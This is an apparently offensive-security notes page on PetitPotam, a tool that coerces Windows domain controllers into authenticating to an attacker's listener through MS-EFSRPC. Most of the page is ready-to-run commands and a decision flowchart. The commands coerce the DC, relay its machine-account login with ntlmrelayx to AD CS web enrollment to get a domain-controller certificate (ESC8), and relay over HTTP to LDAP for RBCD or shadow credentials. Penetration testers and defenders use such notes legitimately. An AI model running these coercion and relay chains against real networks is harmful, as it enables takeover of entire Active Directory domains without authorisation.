# PetitPotam

**Tags:** `#petitpotam` `#ntlmcoercion` `#efsrpc` `#relay` `#activedirectory` `#lateralmovement`

Python script (topotam) that makes a Windows host, typically a Domain Controller, authenticate to a machine you control by abusing MS-EFSRPC. Unauthenticated on unpatched DCs; with any domain account it can still work on patched ones. [[Tools/Lateral Movement/Coercer|Coercer]] and NetExec's `coerce_plus` cover this and the other coercion methods, so use PetitPotam when you want just this one, or have no credentials.

**Source:** https://github.com/topotam/PetitPotam
**Install:** `git clone https://github.com/topotam/PetitPotam` (needs only `impacket`, already on Kali)

> [!note] **Checked 2026-12-22** by reading the tool's current source and running its help output. **Not run against a Windows target** (none here), so the attack results are from the source and Microsoft's documentation, not a lab.

---

## Usage

**The listener comes first, then the target.** Swapping them is the usual mistake.

```bash
# No credentials (unpatched DC)
python3 PetitPotam.py <listener> <dc>

# With any domain account
python3 PetitPotam.py -d <domain> -u <user> -p '<pass>' <listener> <dc>
python3 PetitPotam.py -d <domain> -u <user> -hashes :<NTHASH> <listener> <dc>
python3 PetitPotam.py -k -no-pass -dc-ip <dc_ip> <listener> dc01.domain.local

# Default pipe (lsarpc) blocked? Try every one
python3 PetitPotam.py -pipe all -d <domain> -u <user> -p '<pass>' <listener> <dc>
```

| Output | Meaning |
|---|---|
| `Got expected ERROR_BAD_NETPATH exception!!` / `Attack worked!` | The target tried to connect. Now check your **listener**; that's the real proof |
| `Got RPC_ACCESS_DENIED!! EfsRpcOpenFileRaw is probably PATCHED!` | First method blocked. The script moves on to `EfsRpcEncryptFileSrv` by itself |
| `Something went wrong, check error status` at connect or bind | Pipe not available, or credentials needed. Try `-pipe all` and an account |

**Patches:** CVE-2021-36942 (August 2021) and CVE-2022-26925 (May 2022) closed the unauthenticated paths. Neither removed coercion by an authenticated user.

---

## What to do with the authentication

Coercion only produces a **machine account** login (`DC01$`). Its password is random and long, so cracking the hash is pointless: relay it, or capture a ticket.

```mermaid
flowchart TD
    A["Coerced host connects<br/>to your listener"] --> B{"Do you control a host with<br/>unconstrained delegation?"}
    B -->|"Yes"| C["Listener = that host's NAME, not its IP<br/>→ capture the DC's TGT"]
    B -->|"No"| D{"Is AD CS web enrollment<br/>open to relay? (ESC8)"}
    D -->|"Yes"| E["Relay SMB → HTTP<br/>→ certificate as DC01$"]
    D -->|"No"| F{"Is WebClient running<br/>on the target?"}
    F -->|"Yes"| G["Coerce over HTTP (name@80/x)<br/>→ relay to LDAP: RBCD / shadow credentials"]
    F -->|"No"| H["Relay SMB → SMB where signing is off<br/>and the machine account is a local admin"]
```

> [!warning] **SMB → LDAP relay normally fails.** Coerced SMB authentication asks for signing, so the DC's LDAP service rejects the relay unless the target is missing the 2019 "drop the MIC" patch (CVE-2019-1040, `ntlmrelayx --remove-mic`). To reach LDAP, you need the target to authenticate over **HTTP**, which means the WebClient service must be running. That's common on workstations and rare on servers and DCs.

```bash
# ESC8: terminal 1, then coerce the DC in terminal 2
impacket-ntlmrelayx -t http://<ca>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
python3 PetitPotam.py -d <domain> -u <user> -p '<pass>' <kali_ip> <dc>

# HTTP coercion: is WebClient running?
nxc smb <target> -u <user> -p '<pass>' -M webdav
# The listener must be a single-label NAME that resolves to Kali (Responder, or an AD DNS record), not an IP
python3 PetitPotam.py -d <domain> -u <user> -p '<pass>' 'KALI@80/x' <target>
```

---

## One command to test every method

```bash
nxc smb <target> -u <user> -p '<pass>' -M coerce_plus                                   # check only
nxc smb <target> -u <user> -p '<pass>' -M coerce_plus -o LISTENER=<kali_ip> METHOD=Petitpotam
```

`coerce_plus` replaced NetExec's old `petitpotam`, `printerbug`, `dfscoerce` and `shadowcoerce` modules, which are now marked `[REMOVED]`.

> [!note] **See also** — [[Services/Active Directory/ADCS|ADCS]] (ESC8, ESC11), [[Tools/Lateral Movement/ntlmrelayx|ntlmrelayx]], [[Tools/Lateral Movement/PrinterBug|PrinterBug]], [[Tools/Lateral Movement/SpoolSample|SpoolSample]], [[Standards & Protocols/NTLM|NTLM]] (why relay works).

---

*Created: 2026-07-27*
*Updated: 2026-12-22*
*Model: claude-opus-5-6*
